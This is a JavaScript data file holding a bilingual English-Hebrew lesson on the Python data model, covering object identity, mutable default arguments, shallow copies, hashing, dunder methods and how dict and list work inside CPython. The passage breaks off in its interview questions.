window.INFRA = window.INFRA || { lessons: [], glossary: [], scenarios: [] };
window.INFRA.designs = window.INFRA.designs || [];

/* Python for Engineers — core language: data model, iterators/generators/decorators, typing & validation, packaging, stdlib for infra */

INFRA.lessons.push({
  id: "py-data-model",
  track: "python",
  order: 1,
  icon: "🧬",
  level: 2,
  minutes: 18,
  title: { en: "The Python Data Model: Names, Objects, Hashing and How dict/list Really Work", he: "ה-Data Model של Python: שמות, אובייקטים, hashing ואיך dict ו-list עובדים באמת" },
  tldr: {
    en: "In Python every value is a heap object and every variable is just a name (a reference) pointing at one. Assignment never copies; mutation is visible through every name; dict keys must be hashable because a dict is an open-addressing hash table keyed by hash(); and list.append is amortized O(1) because CPython over-allocates.",
    he: "ב-Python כל ערך הוא אובייקט על ה-heap וכל משתנה הוא רק שם (reference) שמצביע עליו. השמה אף פעם לא מעתיקה; שינוי של אובייקט נראה דרך כל השמות שמצביעים עליו; מפתחות של dict חייבים להיות hashable כי dict הוא hash table עם open addressing לפי hash(); ו-list.append הוא O(1) בממוצע (amortized) כי CPython מקצה מראש יותר מקום."
  },
  analogy: {
    en: "Objects are packages in a warehouse; variables are sticky labels. 'b = a' does not build a second package, it sticks a second label on the same box. If you open the box through label b and add a sock, label a sees the sock too. A dict is the warehouse's shelf system: the shelf number is computed from the label printed on the box (its hash), so if you could rewrite that label after shelving, nobody would ever find the box again. That is why keys must be immutable.",
    he: "אובייקטים הם חבילות במחסן; משתנים הם מדבקות. 'b = a' לא בונה חבילה שנייה, אלא מדביק מדבקה שנייה על אותה קופסה. אם פתחת את הקופסה דרך המדבקה b והוספת גרב, גם המדבקה a רואה את הגרב. dict הוא מערכת המדפים של המחסן: מספר המדף מחושב מהתווית שמודפסת על הקופסה (ה-hash), ואם היה אפשר לשנות את התווית אחרי שהקופסה כבר על המדף, אף אחד לא היה מוצא אותה שוב. בגלל זה מפתחות חייבים להיות immutable."
  },
  sections: [
    {
      h: { en: "Names vs objects: identity, type, value", he: "שמות מול אובייקטים: identity, type, value" },
      body: {
        en: `<p>Every object has three things: an <strong>identity</strong> (<code>id(x)</code>, in CPython the memory address), a <strong>type</strong> (fixed for life) and a <strong>value</strong>. A variable is an entry in a namespace dict that maps a name to an object. Assignment binds a name; it never copies.</p>
<pre>&gt;&gt;&gt; a = [1, 2, 3]
&gt;&gt;&gt; b = a              # second name, same object
&gt;&gt;&gt; b.append(4)
&gt;&gt;&gt; a
[1, 2, 3, 4]
&gt;&gt;&gt; a is b, id(a) == id(b)
(True, True)
&gt;&gt;&gt; b = b + [5]        # + builds a NEW list and rebinds b
&gt;&gt;&gt; a is b
False
&gt;&gt;&gt; a += [5]           # += on a list mutates in place (list.__iadd__)</pre>
<p>Function arguments work the same way ("call by sharing"): the function gets a new name for the caller's object. Mutating it is visible to the caller; rebinding the parameter is not.</p>
<table>
<tr><th>Immutable</th><th>Mutable</th></tr>
<tr><td><code>int float bool str bytes tuple frozenset None</code></td><td><code>list dict set bytearray</code>, most class instances</td></tr>
</table>
<p><strong><code>is</code> vs <code>==</code>:</strong> <code>is</code> compares identity (same object), <code>==</code> calls <code>__eq__</code> (same value). Use <code>is</code> only for singletons: <code>x is None</code>, sentinels, <code>True/False</code> in rare cases.</p>
<pre>&gt;&gt;&gt; x = int("256"); y = int("256"); x is y
True        # CPython caches small ints -5..256
&gt;&gt;&gt; x = int("257"); y = int("257"); x is y
False       # two separate objects with equal value
&gt;&gt;&gt; s = "user_id"; t = "user" + "_id"; s is t
True        # identifier-like constants are interned (implementation detail!)</pre>
<blockquote>⚠️ Production tip: small-int caching and string interning are CPython implementation details. Code like <code>if status is 200</code> works in tests and breaks on the first value outside the cache. Python 3.8+ even emits <code>SyntaxWarning: "is" with a literal</code>.</blockquote>`,
        he: `<p>לכל אובייקט יש שלושה דברים: <strong>identity</strong> (<code>id(x)</code>, ב-CPython זו כתובת הזיכרון), <strong>type</strong> (קבוע לכל החיים) ו-<strong>value</strong>. משתנה הוא רשומה ב-dict של namespace שממפה שם לאובייקט. השמה קושרת שם; היא אף פעם לא מעתיקה.</p>
<pre>&gt;&gt;&gt; a = [1, 2, 3]
&gt;&gt;&gt; b = a              # second name, same object
&gt;&gt;&gt; b.append(4)
&gt;&gt;&gt; a
[1, 2, 3, 4]
&gt;&gt;&gt; a is b, id(a) == id(b)
(True, True)
&gt;&gt;&gt; b = b + [5]        # + builds a NEW list and rebinds b
&gt;&gt;&gt; a is b
False
&gt;&gt;&gt; a += [5]           # += on a list mutates in place (list.__iadd__)</pre>
<p>ארגומנטים של פונקציה עובדים בדיוק כך ("call by sharing"): הפונקציה מקבלת שם חדש לאובייקט של הקורא. שינוי של האובייקט נראה אצל הקורא; קישור מחדש של הפרמטר לא נראה.</p>
<table>
<tr><th>Immutable</th><th>Mutable</th></tr>
<tr><td><code>int float bool str bytes tuple frozenset None</code></td><td><code>list dict set bytearray</code>, ורוב המופעים של מחלקות</td></tr>
</table>
<p><strong><code>is</code> מול <code>==</code>:</strong> האופרטור <code>is</code> משווה identity (אותו אובייקט), ו-<code>==</code> קורא ל-<code>__eq__</code> (אותו ערך). משתמשים ב-<code>is</code> רק עבור singletons: <code>x is None</code>, sentinels, ולעתים נדירות <code>True/False</code>.</p>
<pre>&gt;&gt;&gt; x = int("256"); y = int("256"); x is y
True        # CPython caches small ints -5..256
&gt;&gt;&gt; x = int("257"); y = int("257"); x is y
False       # two separate objects with equal value
&gt;&gt;&gt; s = "user_id"; t = "user" + "_id"; s is t
True        # identifier-like constants are interned (implementation detail!)</pre>
<blockquote>⚠️ טיפ לפרודקשן: ה-cache של מספרים קטנים וה-interning של מחרוזות הם פרטי מימוש של CPython. קוד כמו <code>if status is 200</code> עובר בבדיקות ונשבר בערך הראשון שמחוץ ל-cache. מאז Python 3.8 יש אפילו אזהרה: <code>SyntaxWarning: "is" with a literal</code>.</blockquote>`
      }
    },
    {
      h: { en: "Two classic traps: mutable defaults and shallow copies", he: "שתי מלכודות קלאסיות: ערכי ברירת מחדל mutable ו-shallow copy" },
      body: {
        en: `<p><strong>Default arguments are evaluated once, when <code>def</code> runs</strong>, and stored on the function object (<code>f.__defaults__</code>). A mutable default is shared by every call.</p>
<pre>def add_tag(tag, tags=[]):          # BUG: one list for the life of the process
    tags.append(tag)
    return tags

add_tag("a")   # ['a']
add_tag("b")   # ['a', 'b']   &lt;- state leaked from the previous call

def add_tag(tag, tags: list[str] | None = None):   # fix: sentinel
    if tags is None:
        tags = []
    tags.append(tag)
    return tags</pre>
<p>In a long-running web worker this is a cross-request data leak: one customer's items appear in another customer's response until the worker restarts. Linters catch it (<code>ruff</code> rule <code>B006</code>).</p>
<p><strong>Copies:</strong> <code>list(x)</code>, <code>x[:]</code>, <code>x.copy()</code>, <code>dict(d)</code> and <code>copy.copy()</code> are <em>shallow</em>: a new outer container holding the <em>same</em> inner objects. <code>copy.deepcopy()</code> recursively copies (and handles cycles with a memo dict), but it is slow and copies things you may not want (locks, clients) unless the class defines <code>__deepcopy__</code>.</p>
<pre>&gt;&gt;&gt; grid = [[0] * 3] * 3        # 3 references to ONE inner list
&gt;&gt;&gt; grid[0][0] = 1; grid
[[1, 0, 0], [1, 0, 0], [1, 0, 0]]
&gt;&gt;&gt; grid = [[0] * 3 for _ in range(3)]   # 3 distinct lists

&gt;&gt;&gt; import copy
&gt;&gt;&gt; cfg = {"limits": {"cpu": "500m"}}
&gt;&gt;&gt; c2 = cfg.copy(); c2["limits"]["cpu"] = "2"
&gt;&gt;&gt; cfg["limits"]["cpu"]
'2'                              # shallow copy shared the inner dict
&gt;&gt;&gt; c3 = copy.deepcopy(cfg)      # fully independent</pre>
<blockquote>💡 Real world: a config loader returned a cached dict; one request handler "temporarily" overrode <code>cfg["timeouts"]["read"]</code> for a slow tenant. Every later request in that worker got the slow timeout. Return copies (or frozen dataclasses / <code>types.MappingProxyType</code>) from shared caches.</blockquote>`,
        he: `<p><strong>ערכי ברירת מחדל מחושבים פעם אחת, כש-<code>def</code> רץ</strong>, ונשמרים על אובייקט הפונקציה (<code>f.__defaults__</code>). ברירת מחדל mutable משותפת לכל הקריאות.</p>
<pre>def add_tag(tag, tags=[]):          # BUG: one list for the life of the process
    tags.append(tag)
    return tags

add_tag("a")   # ['a']
add_tag("b")   # ['a', 'b']   &lt;- state leaked from the previous call

def add_tag(tag, tags: list[str] | None = None):   # fix: sentinel
    if tags is None:
        tags = []
    tags.append(tag)
    return tags</pre>
<p>ב-worker של שרת web שרץ זמן רב זו דליפת מידע בין בקשות: פריטים של לקוח אחד מופיעים בתשובה של לקוח אחר עד שה-worker עולה מחדש. Linters תופסים את זה (כלל <code>B006</code> של <code>ruff</code>).</p>
<p><strong>העתקות:</strong> <code>list(x)</code>, <code>x[:]</code>, <code>x.copy()</code>, <code>dict(d)</code> ו-<code>copy.copy()</code> הן <em>shallow</em>: מיכל חיצוני חדש שמחזיק את <em>אותם</em> אובייקטים פנימיים. <code>copy.deepcopy()</code> מעתיק רקורסיבית (ומטפל במעגלים בעזרת memo dict), אבל הוא איטי ומעתיק גם דברים שאולי לא רצית (locks, clients), אלא אם המחלקה מגדירה <code>__deepcopy__</code>.</p>
<pre>&gt;&gt;&gt; grid = [[0] * 3] * 3        # 3 references to ONE inner list
&gt;&gt;&gt; grid[0][0] = 1; grid
[[1, 0, 0], [1, 0, 0], [1, 0, 0]]
&gt;&gt;&gt; grid = [[0] * 3 for _ in range(3)]   # 3 distinct lists

&gt;&gt;&gt; import copy
&gt;&gt;&gt; cfg = {"limits": {"cpu": "500m"}}
&gt;&gt;&gt; c2 = cfg.copy(); c2["limits"]["cpu"] = "2"
&gt;&gt;&gt; cfg["limits"]["cpu"]
'2'                              # shallow copy shared the inner dict
&gt;&gt;&gt; c3 = copy.deepcopy(cfg)      # fully independent</pre>
<blockquote>💡 מהשטח: config loader החזיר dict מתוך cache; handler אחד "זמנית" דרס את <code>cfg["timeouts"]["read"]</code> בשביל tenant איטי. כל הבקשות הבאות באותו worker קיבלו את ה-timeout האיטי. מ-cache משותף מחזירים העתק (או frozen dataclass, או <code>types.MappingProxyType</code>).</blockquote>`
      }
    },
    {
      h: { en: "Hashability and the __eq__/__hash__ contract", he: "Hashability והחוזה בין __eq__ ל-__hash__" },
      body: {
        en: `<p>An object is <strong>hashable</strong> if it has a <code>__hash__</code> that never changes during its lifetime and an <code>__eq__</code> to compare with. The contract: <strong>if <code>a == b</code> then <code>hash(a) == hash(b)</code></strong> (the reverse need not hold: collisions are allowed). Only hashable objects can be dict keys or set members.</p>
<ul>
<li><code>tuple</code> is hashable only if everything inside is: <code>hash((1, [2]))</code> raises <code>TypeError: unhashable type: 'list'</code>.</li>
<li>Define <code>__eq__</code> without <code>__hash__</code> and Python sets <code>__hash__ = None</code>: the class becomes unhashable. This is deliberate: the default identity hash would violate the contract.</li>
<li>Plain class instances hash by identity, which is fine as long as equality is identity too.</li>
<li><code>@dataclass</code> with <code>eq=True</code> (the default) makes instances unhashable; <code>@dataclass(frozen=True)</code> generates a <code>__hash__</code> from the fields.</li>
</ul>
<pre>class Endpoint:
    def __init__(self, host, port):
        self.host, self.port = host, port
    def __eq__(self, other):
        return isinstance(other, Endpoint) and (self.host, self.port) == (other.host, other.port)
    def __hash__(self):
        return hash((self.host, self.port))   # same fields as __eq__
    def __repr__(self):
        return f"Endpoint({self.host!r}, {self.port})"

seen = {Endpoint("db1", 5432)}
Endpoint("db1", 5432) in seen    # True

e = Endpoint("db1", 5432); seen.add(e)
e.port = 6432                    # mutated a key that is already inside the set
e in seen                        # False: it sits in the bucket of the OLD hash</pre>
<p>That last line is why dict keys should be immutable: the table stores each entry at a slot derived from its hash at insertion time. Change the hash and the entry is lost in the wrong slot.</p>
<blockquote>⚠️ Production tip: <code>str</code> and <code>bytes</code> hashes are randomized per process (<code>PYTHONHASHSEED</code>) to block hash-flooding DoS attacks. Never persist <code>hash()</code> or use it to shard data across machines; use <code>hashlib</code> (e.g. <code>hashlib.blake2b</code>) or a real consistent-hash function.</blockquote>`,
        he: `<p>אובייקט הוא <strong>hashable</strong> אם יש לו <code>__hash__</code> שלא משתנה לאורך כל חייו ו-<code>__eq__</code> להשוואה. החוזה: <strong>אם <code>a == b</code> אז <code>hash(a) == hash(b)</code></strong> (ההפך לא חייב להתקיים: מותרות התנגשויות). רק אובייקטים hashable יכולים להיות מפתחות ב-dict או איברים ב-set.</p>
<ul>
<li><code>tuple</code> הוא hashable רק אם כל מה שבתוכו hashable: <code>hash((1, [2]))</code> זורק <code>TypeError: unhashable type: 'list'</code>.</li>
<li>אם מגדירים <code>__eq__</code> בלי <code>__hash__</code>, Python קובע <code>__hash__ = None</code> והמחלקה הופכת ל-unhashable. זה מכוון: ה-hash הדיפולטי לפי identity היה שובר את החוזה.</li>
<li>מופעים של מחלקה רגילה עושים hash לפי identity, וזה בסדר כל עוד גם השוויון הוא לפי identity.</li>
<li><code>@dataclass</code> עם <code>eq=True</code> (ברירת המחדל) הופך את המופעים ל-unhashable; <code>@dataclass(frozen=True)</code> מייצר <code>__hash__</code> מהשדות.</li>
</ul>
<pre>class Endpoint:
    def __init__(self, host, port):
        self.host, self.port = host, port
    def __eq__(self, other):
        return isinstance(other, Endpoint) and (self.host, self.port) == (other.host, other.port)
    def __hash__(self):
        return hash((self.host, self.port))   # same fields as __eq__
    def __repr__(self):
        return f"Endpoint({self.host!r}, {self.port})"

seen = {Endpoint("db1", 5432)}
Endpoint("db1", 5432) in seen    # True

e = Endpoint("db1", 5432); seen.add(e)
e.port = 6432                    # mutated a key that is already inside the set
e in seen                        # False: it sits in the bucket of the OLD hash</pre>
<p>השורה האחרונה היא הסיבה שמפתחות של dict צריכים להיות immutable: הטבלה שומרת כל רשומה ב-slot שנגזר מה-hash שלה ברגע ההכנסה. אם ה-hash משתנה, הרשומה הולכת לאיבוד ב-slot הלא נכון.</p>
<blockquote>⚠️ טיפ לפרודקשן: ה-hash של <code>str</code> ו-<code>bytes</code> אקראי בכל process (<code>PYTHONHASHSEED</code>) כדי לחסום מתקפות DoS של hash flooding. לעולם אל תשמור <code>hash()</code> לדיסק ואל תשתמש בו כדי לחלק מידע בין מכונות; השתמש ב-<code>hashlib</code> (למשל <code>hashlib.blake2b</code>) או בפונקציית consistent hashing אמיתית.</blockquote>`
      }
    },
    {
      h: { en: "Dunder methods: how syntax maps to protocols", he: "Dunder methods: איך התחביר ממופה לפרוטוקולים" },
      body: {
        en: `<p>Python syntax is sugar for special ("dunder") method calls on the <em>type</em>. Implement the method and your object plugs into the language.</p>
<table>
<tr><th>You write</th><th>Python calls</th><th>Notes</th></tr>
<tr><td><code>repr(x)</code>, REPL, logs, debugger</td><td><code>__repr__</code></td><td>Unambiguous, for developers. Aim for <code>Endpoint('db1', 5432)</code>.</td></tr>
<tr><td><code>str(x)</code>, <code>print</code>, f-strings</td><td><code>__str__</code></td><td>Falls back to <code>__repr__</code>.</td></tr>
<tr><td><code>a == b</code>, <code>hash(a)</code></td><td><code>__eq__</code>, <code>__hash__</code></td><td>Return <code>NotImplemented</code> for unknown types, not <code>False</code>.</td></tr>
<tr><td><code>len(x)</code>, <code>if x:</code></td><td><code>__len__</code>, <code>__bool__</code></td><td>Truthiness uses <code>__bool__</code>, else <code>__len__</code> != 0.</td></tr>
<tr><td><code>for i in x</code></td><td><code>__iter__</code> (then <code>__next__</code>)</td><td>Falls back to <code>__getitem__</code> with 0, 1, 2… (legacy).</td></tr>
<tr><td><code>x[k]</code>, <code>x[k] = v</code>, <code>k in x</code></td><td><code>__getitem__</code>, <code>__setitem__</code>, <code>__contains__</code></td><td><code>in</code> falls back to iterating: O(n).</td></tr>
<tr><td><code>with x as y:</code></td><td><code>__enter__</code>, <code>__exit__</code></td><td><code>__exit__</code> runs on exceptions too; returning True swallows them.</td></tr>
<tr><td><code>f(...)</code></td><td><code>__call__</code></td><td>Callable objects: stateful decorators, strategies.</td></tr>
<tr><td><code>obj.attr</code> miss</td><td><code>__getattr__</code></td><td>Only on lookup failure; <code>__getattribute__</code> runs on every access (slow, rarely needed).</td></tr>
</table>
<pre>class Pool:
    def __init__(self, conns): self._conns = list(conns)
    def __len__(self):  return len(self._conns)
    def __iter__(self): return iter(self._conns)
    def __enter__(self): return self
    def __exit__(self, exc_type, exc, tb):
        for c in self._conns: c.close()
        return False                      # don't swallow exceptions
    def __repr__(self): return f"Pool(size={len(self)})"</pre>
<p>Lookups go through the type, not the instance: <code>len(x)</code> calls <code>type(x).__len__(x)</code>, so setting <code>x.__len__ = ...</code> on an instance does nothing. <code>__slots__ = ("host", "port")</code> removes the per-instance <code>__dict__</code>: roughly 40-60% less memory per object for millions of small objects, and typos like <code>e.prot = 1</code> raise <code>AttributeError</code>.</p>`,
        he: `<p>התחביר של Python הוא סוכר לקריאות של מתודות מיוחדות ("dunder") על ה-<em>type</em>. מממשים את המתודה, והאובייקט שלך מתחבר לשפה.</p>
<table>
<tr><th>אתה כותב</th><th>Python קורא ל-</th><th>הערות</th></tr>
<tr><td><code>repr(x)</code>, REPL, לוגים, debugger</td><td><code>__repr__</code></td><td>חד-משמעי, בשביל מפתחים. כוון ל-<code>Endpoint('db1', 5432)</code>.</td></tr>
<tr><td><code>str(x)</code>, <code>print</code>, f-strings</td><td><code>__str__</code></td><td>אם אין, נופל ל-<code>__repr__</code>.</td></tr>
<tr><td><code>a == b</code>, <code>hash(a)</code></td><td><code>__eq__</code>, <code>__hash__</code></td><td>לטיפוס לא מוכר מחזירים <code>NotImplemented</code>, לא <code>False</code>.</td></tr>
<tr><td><code>len(x)</code>, <code>if x:</code></td><td><code>__len__</code>, <code>__bool__</code></td><td>אמת/שקר נקבע לפי <code>__bool__</code>, ואם אין, לפי <code>__len__</code> שונה מ-0.</td></tr>
<tr><td><code>for i in x</code></td><td><code>__iter__</code> (ואז <code>__next__</code>)</td><td>אם אין, נופל ל-<code>__getitem__</code> עם 0, 1, 2… (מורשת).</td></tr>
<tr><td><code>x[k]</code>, <code>x[k] = v</code>, <code>k in x</code></td><td><code>__getitem__</code>, <code>__setitem__</code>, <code>__contains__</code></td><td>בלי <code>__contains__</code>, האופרטור <code>in</code> עובר על הכל: O(n).</td></tr>
<tr><td><code>with x as y:</code></td><td><code>__enter__</code>, <code>__exit__</code></td><td><code>__exit__</code> רץ גם כשיש exception; אם הוא מחזיר True, ה-exception נבלע.</td></tr>
<tr><td><code>f(...)</code></td><td><code>__call__</code></td><td>אובייקטים שאפשר לקרוא להם: decorators עם state, strategies.</td></tr>
<tr><td>גישה ל-<code>obj.attr</code> שלא קיים</td><td><code>__getattr__</code></td><td>רק כשהחיפוש נכשל; <code>__getattribute__</code> רץ בכל גישה (איטי, כמעט אף פעם לא צריך).</td></tr>
</table>
<pre>class Pool:
    def __init__(self, conns): self._conns = list(conns)
    def __len__(self):  return len(self._conns)
    def __iter__(self): return iter(self._conns)
    def __enter__(self): return self
    def __exit__(self, exc_type, exc, tb):
        for c in self._conns: c.close()
        return False                      # don't swallow exceptions
    def __repr__(self): return f"Pool(size={len(self)})"</pre>
<p>החיפוש עובר דרך ה-type, לא דרך המופע: <code>len(x)</code> קורא ל-<code>type(x).__len__(x)</code>, ולכן <code>x.__len__ = ...</code> על מופע לא משנה כלום. <code>__slots__ = ("host", "port")</code> מבטל את ה-<code>__dict__</code> של כל מופע: בערך 40-60% פחות זיכרון לאובייקט כשיש מיליוני אובייקטים קטנים, ושגיאת כתיב כמו <code>e.prot = 1</code> זורקת <code>AttributeError</code>.</p>`
      }
    },
    {
      h: { en: "How dict and list really work (and the complexity table)", he: "איך dict ו-list עובדים באמת (וטבלת הסיבוכיות)" },
      body: {
        en: `<p><strong>dict</strong> (CPython 3.6+ "compact dict") is two arrays: a sparse <em>indices</em> table and a dense <em>entries</em> array of <code>(hash, key, value)</code> in insertion order. Lookup: compute <code>hash(key)</code>, take the low bits as a slot in the indices table, follow it to an entry, compare the stored hash and then the key with <code>==</code>. On collision it probes other slots (open addressing with a perturbed probe sequence, not chaining). When the table is about 2/3 full it resizes and reinserts everything: one O(n) step that keeps the average at O(1).</p>
<ul>
<li>Insertion order is a <strong>language guarantee since Python 3.7</strong> (a side effect of the dense entries array in 3.6).</li>
<li>Deleting leaves a "dummy" slot so probe chains don't break; heavy delete/insert churn can keep a dict larger than its content.</li>
<li><code>set</code> is a similar hash table with keys only (and no ordering guarantee).</li>
</ul>
<p><strong>list</strong> is a dynamic array of pointers (8 bytes each on 64-bit). When it fills, CPython grows the allocation by about 1/8 plus a constant, so most appends just write into spare capacity. That is why <code>append</code> is <strong>amortized O(1)</strong> while <code>insert(0, x)</code> must shift every pointer: O(n).</p>
<pre>$ python -c "import sys; l=[]; [print(len(l), sys.getsizeof(l)) or l.append(0) for _ in range(18)]" | uniq -f1
0 56       # empty list object header
1 88       # capacity 4
5 120      # capacity 8
9 184      # capacity 16
17 248     # capacity 24   (CPython 3.12, 64-bit)</pre>
<table>
<tr><th>Operation</th><th>Average</th><th>Watch out</th></tr>
<tr><td><code>list.append / pop()</code></td><td>O(1) amortized</td><td>Occasional O(n) resize</td></tr>
<tr><td><code>list.insert(0,x) / pop(0) / remove(x)</code></td><td>O(n)</td><td>Use <code>collections.deque</code> for queues: O(1) both ends</td></tr>
<tr><td><code>x in list</code>, <code>list.index</code></td><td>O(n)</td><td>Convert to <code>set</code> if you check membership in a loop</td></tr>
<tr><td><code>list[i]</code>, <code>len()</code></td><td>O(1)</td><td></td></tr>
<tr><td><code>list[a:b]</code></td><td>O(b-a)</td><td>Slicing copies</td></tr>
<tr><td><code>list.sort() / sorted()</code></td><td>O(n log n)</td><td>Timsort (Powersort merge policy in 3.11+), stable, O(n) on sorted runs</td></tr>
<tr><td><code>dict/set get, set, in, del</code></td><td>O(1)</td><td>O(n) worst case on pathological collisions</td></tr>
<tr><td><code>heapq.heappush / heappop</code></td><td>O(log n)</td><td>Min-heap only; negate for max</td></tr>
<tr><td><code>str += str</code> in a loop</td><td>O(n) each</td><td>Use <code>"".join(parts)</code></td></tr>
</table>
<blockquote>💡 Real world: a dedupe job did <code>if event_id not in seen_list</code> over 2M events: about 2 trillion comparisons, 40 minutes. Switching <code>seen_list</code> to a <code>set</code> made it 3 seconds. Most "Python is slow" tickets are an O(n) operation inside a loop.</blockquote>`,
        he: `<p><strong>dict</strong> (ה-"compact dict" של CPython מגרסה 3.6) הוא שני מערכים: טבלת <em>indices</em> דלילה ומערך <em>entries</em> צפוף של <code>(hash, key, value)</code> לפי סדר ההכנסה. חיפוש: מחשבים <code>hash(key)</code>, לוקחים את הביטים הנמוכים כ-slot בטבלת ה-indices, עוברים ממנו לרשומה, משווים את ה-hash השמור ואז את המפתח עם <code>==</code>. בהתנגשות בודקים slots אחרים (open addressing עם רצף בדיקות מעורבל, לא chaining). כשהטבלה מלאה בערך ב-2/3 היא גדלה ומכניסה מחדש את הכל: צעד אחד של O(n) ששומר על ממוצע של O(1).</p>
<ul>
<li>סדר ההכנסה הוא <strong>הבטחה של השפה מאז Python 3.7</strong> (בגרסה 3.6 זה היה תוצר לוואי של מערך ה-entries הצפוף).</li>
<li>מחיקה משאירה slot מסוג "dummy" כדי לא לשבור את רצפי הבדיקה; הרבה מחיקות והכנסות יכולות להשאיר dict גדול יותר מהתוכן שלו.</li>
<li><code>set</code> הוא hash table דומה עם מפתחות בלבד (ובלי הבטחה לסדר).</li>
</ul>
<p><strong>list</strong> הוא מערך דינמי של מצביעים (8 בתים כל אחד ב-64 ביט). כשהוא מתמלא, CPython מגדיל את ההקצאה בערך ב-1/8 ועוד קבוע, כך שרוב ה-appends פשוט כותבים לקיבולת הפנויה. בגלל זה <code>append</code> הוא <strong>O(1) amortized</strong>, בזמן ש-<code>insert(0, x)</code> חייב להזיז את כל המצביעים: O(n).</p>
<pre>$ python -c "import sys; l=[]; [print(len(l), sys.getsizeof(l)) or l.append(0) for _ in range(18)]" | uniq -f1
0 56       # empty list object header
1 88       # capacity 4
5 120      # capacity 8
9 184      # capacity 16
17 248     # capacity 24   (CPython 3.12, 64-bit)</pre>
<table>
<tr><th>פעולה</th><th>ממוצע</th><th>שים לב</th></tr>
<tr><td><code>list.append / pop()</code></td><td>O(1) amortized</td><td>מדי פעם resize של O(n)</td></tr>
<tr><td><code>list.insert(0,x) / pop(0) / remove(x)</code></td><td>O(n)</td><td>לתורים השתמש ב-<code>collections.deque</code>: O(1) בשני הקצוות</td></tr>
<tr><td><code>x in list</code>, <code>list.index</code></td><td>O(n)</td><td>אם בודקים שייכות בתוך לולאה, המר ל-<code>set</code></td></tr>
<tr><td><code>list[i]</code>, <code>len()</code></td><td>O(1)</td><td></td></tr>
<tr><td><code>list[a:b]</code></td><td>O(b-a)</td><td>slicing מעתיק</td></tr>
<tr><td><code>list.sort() / sorted()</code></td><td>O(n log n)</td><td>Timsort (עם מדיניות המיזוג Powersort מגרסה 3.11), יציב, O(n) על רצפים ממוינים</td></tr>
<tr><td><code>dict/set get, set, in, del</code></td><td>O(1)</td><td>O(n) במקרה הגרוע, בהתנגשויות פתולוגיות</td></tr>
<tr><td><code>heapq.heappush / heappop</code></td><td>O(log n)</td><td>רק min-heap; ל-max הופכים סימן</td></tr>
<tr><td><code>str += str</code> בתוך לולאה</td><td>O(n) כל פעם</td><td>השתמש ב-<code>"".join(parts)</code></td></tr>
</table>
<blockquote>💡 מהשטח: job של dedupe הריץ <code>if event_id not in seen_list</code> על 2M אירועים: בערך 2 טריליון השוואות, 40 דקות. החלפה של <code>seen_list</code> ל-<code>set</code> הורידה את זה ל-3 שניות. רוב ה-tickets של "Python איטי" הם פעולת O(n) בתוך לולאה.</blockquote>`
      }
    }
  ],
  diagram: "names (namespace dict)        heap objects\n  a  ─────────────┐\n                  ├──────▶  list [1, 2, 3, 4]   (id 0x7f..a0, refcount 2)\n  b  ─────────────┘\n  c  ────────────────────▶  int 257\n\ndict (compact, CPython 3.6+)\n  indices: [ -, 1, -, 0, -, -, 2, - ]      slot = hash(key) & (size-1), probe on collision\n  entries: 0:(h('api'), 'api', 8080)\n           1:(h('db'),  'db',  5432)       <- dense, insertion order\n           2:(h('redis'),'redis',6379)",
  handsOn: [
    { cmd: `python -c "a=[1]; b=a; b.append(2); print(a, a is b, id(a)==id(b))"`, what: { en: "Prove that assignment shares one object: both names see the mutation.", he: "הוכחה שהשמה חולקת אובייקט אחד: שני השמות רואים את השינוי." } },
    { cmd: `python -c "def f(x, acc=[]): acc.append(x); return acc
print(f(1), f(2), f.__defaults__)"`, what: { en: "See the mutable default argument living on the function object.", he: "תראה את ערך ברירת המחדל ה-mutable שחי על אובייקט הפונקציה." } },
    { cmd: `python -c "import sys; l=[]; [print(len(l), sys.getsizeof(l)) or l.append(0) for _ in range(40)]"`, what: { en: "Watch list over-allocation: the size jumps only every few appends.", he: "תראה את ה-over-allocation של list: הגודל קופץ רק כל כמה appends." } },
    { cmd: `python -c "print(hash('abc'))"; python -c "print(hash('abc'))"; PYTHONHASHSEED=0 python -c "print(hash('abc'))"`, what: { en: "String hashes change between processes unless PYTHONHASHSEED is fixed. Never persist hash().", he: "ה-hash של מחרוזות משתנה בין processes, אלא אם PYTHONHASHSEED קבוע. אל תשמור hash() לדיסק." } },
    { cmd: `python -m timeit -s "l=list(range(100_000)); s=set(l)" "99_999 in l"; python -m timeit -s "l=list(range(100_000)); s=set(l)" "99_999 in s"`, what: { en: "Measure O(n) list membership against O(1) set membership.", he: "מדוד שייכות O(n) ב-list מול שייכות O(1) ב-set." } }
  ],
  mnemonic: {
    en: "Labels, not boxes. Equal must hash equal. Defaults are born once. Append is cheap, insert(0) is a queue at the bank.",
    he: "מדבקות, לא קופסאות. שווים חייבים hash שווה. ברירות מחדל נולדות פעם אחת. append זול, insert(0) זה תור בבנק."
  },
  pitfalls: [
    { en: "Using <code>is</code> to compare numbers or strings. It works for small ints and interned strings in tests and fails in production on values outside the cache. Use <code>==</code>; keep <code>is</code> for None and sentinels.", he: "שימוש ב-is כדי להשוות מספרים או מחרוזות. זה עובד בבדיקות על מספרים קטנים ומחרוזות interned, ונכשל בפרודקשן על ערכים מחוץ ל-cache. השתמש ב-==, ושמור את is ל-None ול-sentinels." },
    { en: "Mutable default arguments (<code>def f(x, cache={})</code>): the object is created once at definition time and shared across all calls and requests in the worker.", he: "ערכי ברירת מחדל mutable (def f(x, cache={})): האובייקט נוצר פעם אחת בזמן ההגדרה ומשותף לכל הקריאות והבקשות ב-worker." },
    { en: "Overriding <code>__eq__</code> without <code>__hash__</code> (the class silently becomes unhashable), or hashing on mutable fields (objects vanish inside sets and dicts after mutation).", he: "דריסה של __eq__ בלי __hash__ (המחלקה הופכת בשקט ל-unhashable), או hash על שדות mutable (אובייקטים נעלמים בתוך sets ו-dicts אחרי שינוי)." },
    { en: "Assuming <code>.copy()</code> is deep. Nested dicts in configs and API payloads stay shared; mutate the copy and you mutate the original.", he: "להניח ש-copy() הוא העתקה עמוקה. dicts מקוננים ב-config וב-payloads של API נשארים משותפים; משנים את ההעתק ומשנים גם את המקור." }
  ],
  interview: [
    {
      q: { en: "Why must dictionary keys be immutable (hashable) in Python?", he: "למה מפתחות של dictionary ב-Python חייבים להיות immutable (hashable)?" },
